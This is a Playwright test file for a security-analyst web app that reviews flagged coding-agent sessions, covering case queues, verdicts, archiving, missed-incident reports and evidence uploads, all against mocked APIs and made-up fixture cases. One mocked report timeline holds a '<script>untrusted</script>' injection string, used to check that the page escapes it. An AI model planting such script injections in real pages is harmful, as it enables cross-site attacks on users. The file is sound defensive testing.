import { test, expect, type Page } from "./dialog-fixture";
import type { Route } from "@playwright/test";
import { readFile } from "node:fs/promises";
import { emptyRiskCases, riskCaseQueue, riskCaseReview } from "./fixtures/risk-cases";
import type { CaseActivity } from "../src/components/case-activity";
import type { CaseBrief } from "../src/components/case-brief";
import type { RiskCase } from "../src/components/risk-cases";
import type { ExerciseContext, InvestigationInputUpload, InvestigationReport } from "../src/lib/session";

test.use({ launchOptions: { ignoreDefaultArgs: ["--hide-scrollbars"] } });
const user = { id: "u", name: "Security analyst", email: "analyst@example.test", roles: ["security_analyst"], tenant: { id: "t", name: "Example organization", slug: "test" } };
const subjects = ["avery.chen", "jordan.lee", "morgan.shah", "riley.brooks", "casey.rivera", "alex"];
const titles = ["Customer export to personal storage", "Production credentials in a tool request", "Authorized credential test fixture", "Unapproved production cleanup", "Untrusted package requested secrets", "Repeated downloads outside the project", "Long command with a retained investigation", "Project data copied to a temporary directory"];
function makeRow(index: number, kind: "sessions" | "users"): RiskCase & { accounts: string[] } {
  return { id: `${kind}-${index}`, kind, identity_kind: kind === "users" && index === 5 ? "account" : "os_user", reported_user: subjects[index % subjects.length],
    accounts: [`${subjects[index % subjects.length]}@example.test`],
    hostname: index === 5 ? "Alex-Laptop" : "Avery-MacBook", product: "codex-cli", outcome: index % 3 === 1 ? "tp" : index % 3 === 2 ? "fp" : "review",
    opened_at: index < 3 ? "2026-10-21T15:00:00Z" : "2026-10-20T15:00:00Z", closed_at: index % 3 === 0 ? null : `2026-10-21T18:${String(59 - index).padStart(2, "0")}:00Z`, version: 1,
    archived_at: null as string | null, archive_eligible: false,
    workflow_state: "review", exercise_assessment: "unknown", investigation_incomplete: false, waiting_reason: "queued",
    severity: "high" as string | null, peak: 98 - index, session_count: kind === "users" ? 9 - index : 1, device_count: kind === "users" && index === 5 ? 2 : 1, report_count: 1,
    title: titles[index], summary: index === 0 ? "Repeated uploads of customer data" : titles[index] };
}

async function mockCases(page: Page) {
  const rows = { sessions: Array.from({ length: 8 }, (_, i) => makeRow(i, "sessions")), users: Array.from({ length: 6 }, (_, i) => makeRow(i, "users")) };
  const state = { failSave: false, failRead: false, malformed: false, noCases: false, legacy: false,
    missedUnsupported: false, missedStatus: 0, missedExisting: false, missedMalformed: false, missedRequests: [] as Record<string, string>[], missedWait: null as Promise<void> | null, detailWait: null as Promise<void> | null,
    repeatIds: [] as string[], failOccurrences: false, coverageUnavailable: false, unsupported: 0, denied: false,
    upload: null as InvestigationInputUpload | null,
    brief: null as CaseBrief | null, activity: null as CaseActivity | null, noReport: false, reportPages: false, reportless: false, denyDetail: false, leadingReportGap: false, reportPageGap: false,
    reused: false, exerciseContext: null as ExerciseContext | null,
    report: null as InvestigationReport | null,
    requests: [] as string[], saved: [] as Record<string, unknown>[], reviewContext: null as Record<string, unknown> | null };
  await page.route("**/api/v1/**", async (route) => {
    const url = new URL(route.request().url()), path = url.pathname.replace("/api/v1/", "");
    if (path === "auth/me") return route.fulfill({ json: { user } });
    if (path === "risk-cases/queue") {
      state.requests.push(url.search);
      if (state.denied) return route.fulfill({ status: 403, json: { error: "Security Analyst role required" } });
      if (state.unsupported) return route.fulfill({ status: state.unsupported, json: { error: "no such route" } });
      if (state.failRead || (url.searchParams.has("repeat_of") && state.failOccurrences)) return route.fulfill({ status: 503, json: { error: url.searchParams.has("repeat_of") ? "Occurrences unavailable" : "Cases unavailable" } });
      if (state.malformed) return route.fulfill({ json: { items: [], counts: {} } });
      return route.fulfill({ json: riskCaseQueue(state.noCases ? [] : rows.sessions, url.searchParams, state.repeatIds, state.coverageUnavailable) });
    }
    if (path === "risk-cases/missed") {
      // Older backends read "missed" as a case ID.
      if (state.missedUnsupported) return route.fulfill({ status: 400, json: { error: "invalid archive id" } });
      // Support is confirmed by a read; every POST is a real report.
      if (route.request().method() === "GET") return route.fulfill({ json: { available: true } });
      expect(route.request().method()).toBe("POST");
      expect(route.request().headers()["x-openaidr-csrf"]).toBe("1");
      const body = route.request().postDataJSON();
      expect(Object.keys(body).sort()).toEqual(["description", "session_id"]);
      state.missedRequests.push(body);
      if (state.missedWait) await state.missedWait;
      if (state.missedStatus) return route.fulfill({ status: state.missedStatus, json: { error: state.missedStatus === 400 ? "description must be nonblank Unicode text" : "Report unavailable" } });
      if (state.missedMalformed) return route.fulfill({ json: { case: rows.sessions[0] } });
      const row = state.missedExisting ? rows.sessions[0] : { ...makeRow(0, "sessions"),
        id: "40000000-0000-4000-8000-000000000001", number: 99, peak: null, severity: null, brief: null, report_count: 0,
        title: "Analyst-reported missed incident", summary: body.description };
      Object.assign(row, { source: "analyst_report", analyst_report: { id: "report-1", session_id: body.session_id,
        description: body.description, reporter_id: user.id, reporter_name: user.name, reported_at: "2026-10-21T20:00:00Z" } });
      if (!state.missedExisting) rows.sessions.push(row);
      return route.fulfill({ json: { case: { ...row, severity: undefined, brief: state.brief }, created: !state.missedExisting, report_id: "report-1", reports: [], offset: 0, has_more: false } });
    }
    if (path === "risk-cases/review") return route.fulfill({ json: riskCaseReview(rows.sessions) });
    if (path === "risk-cases/exercise-run") return route.fulfill({ json: { items: rows.sessions.filter((row) => row.outcome === "review" && !row.archived_at &&
      row.routing_status === "confirmed" && row.review_routing?.kind !== "false_alarm" && row.review_routing?.run === url.searchParams.get("run")) } });
    if (path === "risk-cases") {
      state.requests.push(url.search);
      if (state.failRead) return route.fulfill({ status: 503, json: { error: "Cases unavailable" } });
      if (state.malformed) return route.fulfill({ json: { groups: {} } });
      const response = emptyRiskCases();
      for (const kind of ["sessions", "users"] as const) {
        const source = state.noCases ? [] : rows[kind];
        const filtered = source.filter((row) =>
          (url.searchParams.get("outcome") === "archived" ? Boolean(row.archived_at) : !row.archived_at &&
            (url.searchParams.get("outcome") === "closed" ? row.outcome !== "review" : row.outcome === url.searchParams.get("outcome"))) &&
          `${row.title} ${row.summary} ${row.reported_user} ${row.hostname} ${row.accounts.join(" ")}`.toLowerCase().includes((url.searchParams.get("q") || "").toLowerCase()));
        const offset = Number(url.searchParams.get(`${kind}_offset`) || 0);
        // A small server page exercises pagination without a large fixture.
        response.groups[kind] = { items: filtered.slice(offset, offset + 2), total: filtered.length, offset, limit: 2 } as typeof response.groups[typeof kind];
      }
      return route.fulfill({ json: response });
    }
    if (path === "risk-cases/archive-incomplete") {
      expect(route.request().method()).toBe("POST");
      expect(route.request().postDataJSON()).toEqual({});
      if (state.failSave) return route.fulfill({ status: 409, json: { error: "Cases changed. Refresh before archiving." } });
      const eligible = rows.sessions.filter((row) => !row.archived_at && row.outcome === "review" && row.archive_eligible);
      for (const row of eligible) { row.archived_at = "2026-10-21T20:00:00Z"; row.version += 1; }
      return route.fulfill({ json: { archived: eligible.length } });
    }
    if (path.startsWith("risk-cases/")) {
      if (state.denyDetail) return route.fulfill({ status: 403, json: { error: "Case access denied" } });
      if (state.detailWait && route.request().method() === "GET") await state.detailWait;
      const row = [...rows.sessions, ...rows.users].find((row) => row.id === path.split("/")[1])!;
      if (route.request().method() === "PATCH") {
        state.saved.push(route.request().postDataJSON());
        if (state.failSave) return route.fulfill({ status: 409, json: { error: "Case changed. Refresh before saving your verdict." } });
        const body = route.request().postDataJSON();
        expect(body.version).toBe(row.version);
        if (typeof body.archived === "boolean") row.archived_at = body.archived ? "2026-10-21T20:00:00Z" : null;
        else if ("review_routing" in body) Object.assign(row, { review_routing: body.review_routing ? { ...body.review_routing, sources: body.review_routing.source_event_ids.map((id: string) => ({ id, sha256: "a".repeat(64) })) } : null, routing_status: "confirmed" });
        else { row.fp_reason = body.fp_reason ?? null; row.verdict_note = body.note ?? null; row.outcome = body.outcome; row.closed_at = body.outcome === "review" ? null : "2026-10-21T20:00:00Z"; }
        row.version += 1;
      }
      if (path.endsWith("/download")) return route.fulfill({ contentType: "text/html", body: "<!doctype html><title>Retained case report</title><p>Jev evidence remains exact</p>" });
      const reportOffset = Number(url.searchParams.get("offset") ?? 0);
      const firstReport = { job_id: "10000000-0000-4000-8000-000000000001", snapshot_id: "20000000-0000-4000-8000-000000000001", attempt_id: "30000000-0000-4000-8000-000000000001", session_id: null, state: state.noReport || state.upload && !state.upload.complete ? "running" : "completed", input_upload: state.upload,
        reused_from: state.reused ? { job_id: "10000000-0000-4000-8000-000000000099", snapshot_id: "20000000-0000-4000-8000-000000000099", attempt_id: "30000000-0000-4000-8000-000000000099" } : null,
        report: state.noReport || state.upload && !state.upload.complete ? null : { exercise_context: state.exerciseContext ?? undefined,
          ...(state.exerciseContext ? { verdict: "true_positive_non_malicious", evidence: [{ source: "target", ordinal: 1, start: 0, end: 1 }] } : {}), title: row.title, summary: "Jev evidence remains exact. " + row.summary, status: row.archive_eligible ? "inconclusive" : state.exerciseContext ? "no_finding" : "finding", reason: row.archive_eligible ? "service_unavailable" : undefined, confidence: "high", findings: [], timeline: [{ description: "Jev evidence remains exact <script>untrusted</script>.", evidence_indices: [] }], gaps: state.exerciseContext ? [] : ["captured_evidence_only"], conclusion: "Retained evidence requires analyst review.", impact: { observed: "An upload was attempted.", potential: "Customer data may leave the approved environment." }, limitations: ["Execution was not confirmed."], ...state.report },
      };
      const reports = state.reportless || row.report_count === 0 ? [] : state.reportPages ? Array.from({ length: reportOffset ? 1 : 20 }, (_, index) => ({ ...firstReport,
        job_id: `10000000-0000-4000-8000-${String(reportOffset + index + 1).padStart(12, "0")}`,
        snapshot_id: `20000000-0000-4000-8000-${String(reportOffset + index + 1).padStart(12, "0")}`,
        attempt_id: `30000000-0000-4000-8000-${String(reportOffset + index + 1).padStart(12, "0")}`,
        reused_from: reportOffset + index ? null : firstReport.reused_from,
        ...(reportOffset && firstReport.report ? { report: { ...firstReport.report, findings: firstReport.report.findings.map((finding) => ({ ...finding, severity: "low" })) } } : {}),
        ...(!reportOffset && (state.reportPageGap || state.leadingReportGap && !index) ? { report: null, state: "inconclusive" } : {}),
      })) : [firstReport];
      state.reviewContext = { schema_version: 1, scope: "displayed_page", case_id: row.id, case_version: row.version, offset: reportOffset, report_count: row.report_count,
        reports: reports.map(({ job_id, snapshot_id, attempt_id, state, report }) => ({ job_id, snapshot_id, attempt_id, state, report_sha256: report ? "a".repeat(64) : null })) };
      return route.fulfill({ json: { case: { ...row, brief: state.brief, ...(row.source === "analyst_report" ? { severity: undefined } : {}) }, activity: state.activity, offset: reportOffset, has_more: state.reportPages && !reportOffset,
        review_context: state.legacy ? undefined : state.reviewContext, reports } });
    }
    if (path === "user-risk") return route.fulfill({ json: { items: [], total_findings: 0 } });
    if (path === "knowledge") return route.fulfill({ json: { enabled: false, revision: 0, documents: [] } });
    return route.fulfill({ json: { items: [], next_cursor: "" } });
  });
  return { rows, state };
}

async function submitFalsePositive(page: Page) {
  const form = page.getByRole("form", { name: "False-positive reason" });
  await form.getByRole("combobox", { name: "Reason", exact: true }).selectOption("benign");
  await form.getByLabel("Note", { exact: true }).fill("Analyst verified the approved work.");
  await form.getByRole("button", { name: "Save and close case" }).click();
}
const casePage = (page: Page) => page.getByRole("region", { name: "Security case", exact: true });
async function backToCases(page: Page) {
  await casePage(page).getByRole("link", { name: "All security cases", exact: true }).click();
  await expect(page.getByRole("group", { name: "Case queues" })).toBeVisible();
}
const tableFor = (page: Page) => page.getByRole("table", { name: "Security cases" });
const queueFor = (page: Page) => page.getByRole("group", { name: "Case queues" });
function expectRequest(state: { requests: string[] }, expected: Record<string, string>) {
  const params = new URLSearchParams(state.requests.at(-1));
  for (const [key, value] of Object.entries(expected)) expect(params.get(key)).toBe(value);
}

test("legacy case bookmarks redirect once with filters, selection, and hash intact", async ({ page, request }, info) => {
  await mockCases(page);
  for (const [old, destination] of [["/security-alerts", "/security-cases"], ["/security-alerts/findings", "/security-cases/findings"],
    ["/detections", "/security-cases"], ["/user-risk", "/security-cases"], ["/user-risk/findings", "/security-cases/findings"]]) {
    const query = "?view=findings&username=Alice%20Smith&source=incident&severity=high&finding=10000000-0000-4000-8000-000000000001";
    const response = await request.get(`${old}${query}`, { maxRedirects: 0 });
    expect(response.status()).toBe(307);
    expect(response.headers().location).toBe(`${destination}${query}`);
    const navigated = await page.goto(`${old}${query}#selected-evidence`);
    await expect(page).toHaveURL(`${destination}${query}#selected-evidence`);
    expect(navigated?.request().redirectedFrom()?.redirectedFrom()).toBeNull();
  }
  await page.goto("/security-cases");
  await expect(tableFor(page)).toBeVisible();
  await page.screenshot({ path: info.outputPath("security-cases-route.png"), fullPage: true, animations: "disabled" });
});

test("case pages are limited to Security Analysts", async ({ page }) => {
  await mockCases(page);
  const restricted = (route: Route) => route.fulfill({ json: { user: { ...user, roles: ["it_admin", "security_leadership"] } } });
  await page.route("**/api/v1/auth/me", restricted);
  const caseReads: string[] = [];
  page.on("request", (request) => { if (new URL(request.url()).pathname.startsWith("/api/v1/risk-cases")) caseReads.push(request.url()); });
  await page.goto("/security-cases/sessions-0");
  await expect(page.getByText("Access restricted", { exact: true })).toBeVisible();
  await expect(casePage(page)).toHaveCount(0);
  await expect(page.getByText(titles[0])).toHaveCount(0);
  expect(caseReads).toEqual([]);
  await page.unroute("**/api/v1/auth/me", restricted);
  const detail = page.waitForRequest("**/api/v1/risk-cases/sessions-0**");
  await page.goto("/security-cases/sessions-0");
  expect((await detail).headers()["x-openaidr-page"]).toBe("/security-cases/:id");
  await expect(casePage(page).getByRole("heading", { name: titles[0], exact: true })).toBeVisible();
});

test("next case follows the filtered queue across pages after a verdict", async ({ page }) => {
  const { rows } = await mockCases(page);
  rows.sessions.slice(0, 4).forEach((row, index) => {
    Object.assign(row, { outcome: "review", closed_at: null, title: `Navigation case ${index}` });
  });
  rows.sessions[1].severity = "low";
  await page.goto("/security-cases?q=Navigation&severity=high");
  await expect(tableFor(page).getByRole("button", { name: /^Open case:/ })).toHaveCount(2);
  await tableFor(page).getByRole("button", { name: "Open case: Navigation case 2", exact: true }).click();

  const next = casePage(page).getByRole("link", { name: "Next case", exact: true });
  await expect(next).toHaveAttribute("href", "/security-cases/sessions-3");
  await casePage(page).getByRole("button", { name: "Not an incident…", exact: true }).click();
  await submitFalsePositive(page);
  await expect(casePage(page).getByRole("button", { name: "Reopen case", exact: true })).toBeEnabled();
  await Promise.all([
    page.waitForResponse((response) => new URL(response.url()).searchParams.get("after") === "sessions-3"),
    next.click(),
  ]);
  await expect(casePage(page).getByRole("heading", { name: "Navigation case 3", exact: true })).toBeVisible();
  await expect(next).toHaveCount(0);
  await backToCases(page);
  await expect(page).toHaveURL("/security-cases?q=Navigation&severity=high");
});

test("repeated cases expand into paginated independent reviews", async ({ page }, info) => {
  const { rows, state } = await mockCases(page);
  for (const [index, row] of rows.sessions.slice(0, 7).entries()) {
    Object.assign(row, { outcome: "review", closed_at: null, title: `Repeated credential request ${index + 1}`,
      summary: "The captured request was repeated in a separate session.",
      reported_user: subjects[0], hostname: "Avery-MacBook", accounts: [`${subjects[0]}@example.test`],
      opened_at: `2026-10-21T15:0${index}:00Z` });
    state.repeatIds.push(row.id);
  }
  await page.goto("/security-cases");
  await expect(queueFor(page).getByRole("button", { name: /^Needs your decision/ })).toHaveText(/Needs your decision1/);
  const group = tableFor(page).getByRole("button", { name: "7 occurrences", exact: true });
  await expect(tableFor(page).locator("tbody > tr")).toHaveCount(1);
  await expect(page.getByText("1–1 of 1 rows", { exact: true })).toBeVisible();
  expectRequest(state, { queue: "attention" });
  state.failOccurrences = true;
  await group.click();
  const occurrences = page.getByRole("region", { name: "Occurrences of Repeated credential request 1" });
  await expect(occurrences.getByText("Occurrences unavailable", { exact: true }).first()).toBeVisible();
  state.failOccurrences = false;
  await occurrences.getByRole("button", { name: /retry/i }).click();
  await expect(occurrences.getByRole("button", { name: /^Open case:/ })).toHaveCount(2);
  await expect(occurrences).toContainText("1–2 of 7 occurrences");
  await occurrences.getByRole("button", { name: "Next occurrences" }).click();
  await expect(occurrences).toContainText("3–4 of 7 occurrences");
  await expect(occurrences).toContainText("Repeated credential request 4");
  await page.screenshot({ path: info.outputPath("grouped-cases.png"), animations: "disabled" });
  const occurrenceTitle = occurrences.getByRole("button", { name: /^Open case:/ }).nth(1);
  await occurrenceTitle.focus(); await page.keyboard.press("Enter");
  const dialog = casePage(page);
  await expect(dialog).toContainText("Repeated credential request 4");
  await expect(page).toHaveURL(new RegExp(`/security-cases/${rows.sessions[3].id}$`));
  await dialog.getByRole("button", { name: "Not an incident…", exact: true }).click();
  await submitFalsePositive(page);
  await expect.poll(() => rows.sessions[3].outcome).toBe("fp");
  expect(rows.sessions.filter((row) => state.repeatIds.includes(row.id) && row.outcome === "fp")).toHaveLength(1);
  expect(state.saved[0]).toMatchObject({ review_context: { case_id: rows.sessions[3].id } });
  await expect(dialog.getByRole("button", { name: "Reopen case", exact: true })).toBeEnabled();
  await backToCases(page);
  await tableFor(page).getByRole("button", { name: "6 occurrences", exact: true }).click();
  await expect(occurrences).toContainText("1–2 of 6 occurrences");
  await page.setViewportSize({ width: 390, height: 740 });
  await expect(occurrences.getByRole("button", { name: /^Open case:/ }).first()).toBeVisible();
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  await page.screenshot({ path: info.outputPath("grouped-cases-phone.png"), animations: "disabled" });
  await occurrences.getByRole("button", { name: "Next occurrences" }).click();
  await expect(occurrences).toContainText("3–4 of 6 occurrences");
  await occurrences.getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(dialog).toContainText("Repeated credential request 3");
  await backToCases(page);
  rows.sessions[0].severity = "critical";
  await page.getByRole("combobox", { name: "Severity", exact: true }).selectOption("critical");
  await expect(tableFor(page).locator("tbody > tr")).toHaveCount(1);
  await expect(occurrences).toHaveCount(0);
});

test("reused investigation retains source links and the current case verdict", async ({ page }, info) => {
  const { state } = await mockCases(page);
  state.reused = true;
  await page.goto("/security-cases");
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const drawer = casePage(page);
  await expect(drawer.getByText(/This evidence was already investigated/)).toBeVisible();
  const link = drawer.getByRole("link", { name: "Open full investigation" });
  const url = new URL((await link.getAttribute("href"))!, "http://localhost");
  expect(url.pathname).toContain("10000000-0000-4000-8000-000000000099");
  expect(url.searchParams.get("attempt")).toBe("30000000-0000-4000-8000-000000000099");
  expect(url.searchParams.get("snapshot")).toBe("20000000-0000-4000-8000-000000000099");
  await page.screenshot({ path: info.outputPath("reused-investigation.png"), animations: "disabled" });
  await drawer.getByRole("button", { name: "Not an incident…" }).click();
  await submitFalsePositive(page);
  await expect(drawer.getByRole("button", { name: "Reopen case" })).toBeVisible();
  expect(state.saved.at(-1)?.review_context).toMatchObject({ case_id: "sessions-0" });
});

test("incomplete cases can be archived and restored without a verdict", async ({ page }, info) => {
  const { rows, state } = await mockCases(page);
  const row = rows.sessions[0];
  row.archive_eligible = true;
  row.severity = null;
  row.title = "Investigation incomplete";
  await page.goto("/security-cases");
  await page.getByRole("button", { name: "Next", exact: true }).click();
  await tableFor(page).getByRole("row").filter({ hasText: row.title }).getByRole("button", { name: /^Open case:/ }).click();
  const dialog = casePage(page);
  await expect(dialog).toContainText("Stopped: service unavailable.");
  await dialog.getByRole("button", { name: "Not an incident…" }).click();
  await expect(dialog.getByRole("form", { name: "False-positive reason" })).toBeVisible();
  state.failSave = true;
  await dialog.getByRole("button", { name: "Archive case", exact: true }).click();
  await expect(dialog.getByText("Case changed. Refresh before saving your verdict.")).toBeVisible();
  expect(row.archived_at).toBeNull();
  state.failSave = false;
  await dialog.getByRole("button", { name: "Archive case", exact: true }).click();
  await expect(dialog.getByRole("button", { name: "Restore case" })).toBeVisible();
  await expect(dialog.getByRole("button", { name: "Not an incident…" })).toHaveCount(0);
  await expect(dialog.getByRole("form", { name: "False-positive reason" })).toHaveCount(0);
  await expect(dialog).toContainText("Evidence and usage history are retained.");
  expect(state.saved.at(-1)).toEqual({ archived: true, version: 1 });
  expect(row.outcome).toBe("review");
  await backToCases(page);
  await expect(tableFor(page)).not.toContainText(row.title);
  await queueFor(page).getByRole("button", { name: /^Closed/ }).click();
  await page.getByRole("button", { name: "Archived cases", exact: true }).click();
  await expect(tableFor(page)).toContainText(row.title);
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).click();
  for (const viewport of [{ width: 1440, height: 1080 }, { width: 390, height: 640 }]) {
    await page.setViewportSize(viewport);
    await expect(dialog.getByRole("button", { name: "Restore case" })).toBeInViewport();
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: info.outputPath(`archived-case-${viewport.width}.png`), animations: "disabled" });
  }
  await dialog.getByRole("button", { name: "Restore case" }).click();
  await expect(dialog.getByRole("button", { name: "Archive case", exact: true })).toBeVisible();
  await expect(dialog.getByRole("form", { name: "False-positive reason" })).toHaveCount(0);
  expect(state.saved.at(-1)).toEqual({ archived: false, version: 2 });
  expect(row.outcome).toBe("review");
  await backToCases(page);
  await queueFor(page).getByRole("button", { name: /^Needs your decision/ }).click();
  await page.getByRole("searchbox", { name: "Search cases" }).fill(row.title);
  await expect(tableFor(page)).toContainText(row.title);
});

test("bulk archive keeps other cases and reports failures without changing the queue", async ({ page }, info) => {
  const { rows, state } = await mockCases(page);
  rows.sessions[0].archive_eligible = rows.sessions[3].archive_eligible = true;
  rows.sessions[0].title = "Investigation incomplete: missing evidence";
  rows.sessions[0].summary = "Some activity records are missing or could not be reviewed.";
  rows.sessions[3].title = "Investigation incomplete";
  rows.sessions[3].summary = "The investigation stopped before it could determine what happened.";
  rows.sessions[0].severity = rows.sessions[3].severity = null;
  await page.goto("/security-cases");
  const bulk = page.getByRole("button", { name: "Archive incomplete", exact: true });
  state.failSave = true;
  await bulk.click();
  await expect(page.getByText("Cases changed. Refresh before archiving.")).toBeVisible();
  expect(rows.sessions.filter((row) => row.archived_at)).toHaveLength(0);
  state.failSave = false;
  await bulk.click();
  await expect(page.getByRole("status")).toContainText("Archived 2 incomplete cases.");
  await expect(tableFor(page)).toContainText(titles[6]);
  await expect(queueFor(page).getByRole("button", { name: /^Needs your decision/ })).toHaveText(/Needs your decision1/);
  await queueFor(page).getByRole("button", { name: /^Closed/ }).click();
  await page.getByRole("button", { name: "Archived cases", exact: true }).click();
  await expect(tableFor(page).locator("tbody tr")).toHaveCount(2);
  await expect(tableFor(page)).toContainText(rows.sessions[0].title);
  await expect(tableFor(page)).toContainText(rows.sessions[3].title);
  await page.screenshot({ path: info.outputPath("archived-cases.png"), animations: "disabled" });
  expect(rows.sessions.every((row, index) => row.outcome === (index % 3 === 1 ? "tp" : index % 3 === 2 ? "fp" : "review"))).toBe(true);
});

test("large evidence uploads show progress and limits in Security Cases", async ({ page }, info) => {
  const { state } = await mockCases(page);
  state.upload = { input_bytes: 10 * 1048576, request_bytes: 8 * 1048576, batches: 3,
    received: [0], complete: false, runtime_seconds: 360 };
  await page.goto("/security-cases");
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const dialog = casePage(page);
  await expect(dialog).toContainText("Evidence upload: 1 of 3 batches · 10.0 MiB total · 8 MiB per request. All evidence retained. Time limit: 6 minutes.");
  for (const viewport of [{ width: 1440, height: 1080 }, { width: 390, height: 844 }]) {
    await page.setViewportSize(viewport);
    await dialog.getByRole("link", { name: "Open full investigation" }).scrollIntoViewIfNeeded();
    await expect(dialog.getByRole("link", { name: "Open full investigation" })).toBeInViewport();
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: info.outputPath(`evidence-upload-${viewport.width}.png`), animations: "disabled" });
  }
  state.upload.received.push(1, 2);
  state.upload.complete = true;
  await backToCases(page);
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(dialog).toContainText("Evidence uploaded: 3 of 3 batches · 10.0 MiB total · 8 MiB per request. All evidence retained. Time limit: 6 minutes.");
});

test("Security Cases filters session queues, searches, pages, and refreshes", async ({ page }) => {
  const { rows, state } = await mockCases(page);
  rows.users.forEach((row) => { row.title = "User-only case must not appear"; });
  await page.goto("/detections");
  await expect(page).toHaveURL(/\/security-cases$/);
  await expect(queueFor(page)).toBeVisible();
  // Old /user-risk bookmarks redirect to the new route and keep their query string.
  await page.goto("/user-risk?view=findings");
  await expect(page).toHaveURL(/\/security-cases\?view=findings$/);
  await expect(page.getByRole("heading", { name: "Findings by reported user" })).toBeVisible();
  await page.getByRole("link", { name: "Back to Security Cases" }).click();
  await expect(page.getByRole("link", { name: "Findings by user" })).toHaveAttribute("href", "/security-cases?view=findings");
  await expect(page.getByRole("heading", { level: 1 })).toHaveText("Security Cases");
  await expect(page.getByText("Review flagged agent activity, investigations, and analyst decisions.")).toBeVisible();
  // Findings are not cases; the full open findings list stays reachable from here.
  await expect(page.getByRole("link", { name: "All findings", exact: true })).toHaveAttribute("href", "/security-cases/findings?status=active");
  const table = tableFor(page), queue = queueFor(page);
  await expect(table.locator("tbody tr")).toHaveCount(2);
  await expect(table).toContainText(titles[0]);
  await expect(page.getByRole("table")).toHaveCount(1);
  await expect(page.getByText("User-only case must not appear")).toHaveCount(0);
  await expect(page.getByText("Policy findings and user totals")).toHaveCount(0);
  await expect(queue.getByRole("button")).toHaveCount(4);
  await expect(queue.locator(".number").first()).toHaveCSS("font-size", "28px");
  await expect(queue.getByRole("button", { name: /^Needs your decision/ })).toHaveAttribute("aria-pressed", "true");
  await expect(queue.getByRole("button", { name: /^Needs your decision/ })).toContainText("3");
  await expect(queue.getByRole("button", { name: /^Investigating/ })).toContainText("9 of 12 selected sessions");
  await expect(page.getByRole("group", { name: "Security case view" })).toHaveCount(0);
  expectRequest(state, { queue: "attention", offset: "0", q: "" });
  await expect(page.getByRole("button", { name: "Previous", exact: true })).toBeDisabled();
  await page.getByRole("button", { name: "Next", exact: true }).click();
  await expect(table.locator("tbody tr")).toHaveCount(1);
  await expect(table).toContainText(titles[6]);
  expectRequest(state, { queue: "attention", offset: "2" });
  await expect(page.getByRole("button", { name: "Next", exact: true })).toBeDisabled();
  await page.getByRole("button", { name: "Previous", exact: true }).click();
  await expect(table).toContainText(titles[0]);
  await page.getByRole("button", { name: "Next", exact: true }).click();
  await expect(table).toContainText(titles[6]);
  // Closing the only case on the last page returns to the previous page instead of an empty table.
  await table.getByRole("row").filter({ hasText: titles[6] }).getByRole("button", { name: /^Open case:/ }).click();
  await casePage(page).getByRole("button", { name: "Not an incident…" }).click();
  await submitFalsePositive(page);
  await expect(casePage(page).getByRole("button", { name: "Reopen case" })).toBeVisible();
  await backToCases(page);
  await expect(table.locator("tbody tr")).toHaveCount(2);
  await expect(table).toContainText(titles[0]);
  await expect(page.getByText("No matching cases", { exact: true })).toHaveCount(0);
  expectRequest(state, { queue: "attention", offset: "0" });
  Object.assign(rows.sessions.find((row) => row.title === titles[6])!, { outcome: "review", closed_at: null });
  await page.getByRole("button", { name: "Refresh cases" }).click();
  await expect(queue.getByRole("button", { name: /^Needs your decision/ })).toHaveText(/Needs your decision3/);
  await page.getByRole("button", { name: "Next", exact: true }).click();
  await expect(table).toContainText(titles[6]);
  await queue.getByRole("button", { name: /^Closed/ }).click();
  await expect(table.locator("tbody tr")).toHaveCount(2);
  await expect(table.locator("tbody tr").nth(0)).toContainText("True positive");
  await expect(table.locator("tbody tr").nth(1)).toContainText("False positive");
  await expect(table.getByRole("button", { name: /^Open case:/ })).toHaveCount(2);
  expectRequest(state, { queue: "closed", offset: "0" });
  await page.getByRole("button", { name: "Next", exact: true }).click();
  await expect(table).toContainText(titles[4]);
  await page.getByRole("searchbox", { name: "Search cases" }).fill("morgan");
  await expect(table.locator("tbody tr")).toHaveCount(1);
  await expect(table).toContainText(titles[2]);
  expectRequest(state, { queue: "closed", offset: "0", q: "morgan" });
  await page.getByRole("searchbox", { name: "Search cases" }).fill("no-such-case");
  await expect(page.getByText("No matching cases", { exact: true })).toBeVisible();
  await expect(page.getByText("Nothing needs a decision", { exact: true })).toHaveCount(0);
  await page.getByRole("searchbox", { name: "Search cases" }).fill("");
  await queue.getByRole("button", { name: /^Needs your decision/ }).click();
  await expect(table).toContainText(titles[0]);
  rows.sessions[0].title = "Updated investigation title";
  await page.getByRole("button", { name: "Refresh cases" }).click();
  await expect(table).toContainText("Updated investigation title");
});

test("case drawer preserves evidence and downloads, handles conflicts, saves and reopens", async ({ page }) => {
  const { state, rows } = await mockCases(page);
  await page.goto("/security-cases");
  await tableFor(page).getByRole("row").filter({ hasText: titles[0] }).click();
  const dialog = casePage(page);
  await expect(dialog.getByRole("heading", { name: titles[0], exact: true })).toBeVisible();
  await expect(dialog.getByLabel("Case timeline").getByText("Jev evidence remains exact <script>untrusted</script>.", { exact: true })).toBeVisible();
  await expect(dialog.locator("script")).toHaveCount(0);
  await expect(dialog.getByRole("link", { name: "Open full investigation" })).toHaveAttribute("href", /attempt=30000000.*snapshot=20000000/);
  const displayedContext = structuredClone(state.reviewContext);
  state.failSave = true;
  await dialog.getByRole("button", { name: "Not an incident…" }).click();
  await submitFalsePositive(page);
  await expect(dialog.getByRole("alert")).toContainText("Case changed. Refresh before saving your verdict.");
  expect(state.saved[0]).toEqual({ outcome: "fp", version: 1, review_context: displayedContext, fp_reason: "benign", note: "Analyst verified the approved work." });
  expect(rows.sessions[0].outcome).toBe("review");
  await expect(dialog.getByRole("button", { name: "Reopen case" })).toHaveCount(0);
  rows.sessions[0].version = 2;
  await dialog.getByRole("button", { name: "Retry", exact: true }).click();
  await expect.poll(() => state.reviewContext?.case_version).toBe(2);
  state.failSave = false;
  await dialog.getByRole("button", { name: "Save and close case" }).click();
  await expect(dialog.getByRole("button", { name: "Reopen case" })).toBeVisible();
  await expect(dialog.getByText("False positive", { exact: true })).toBeVisible();
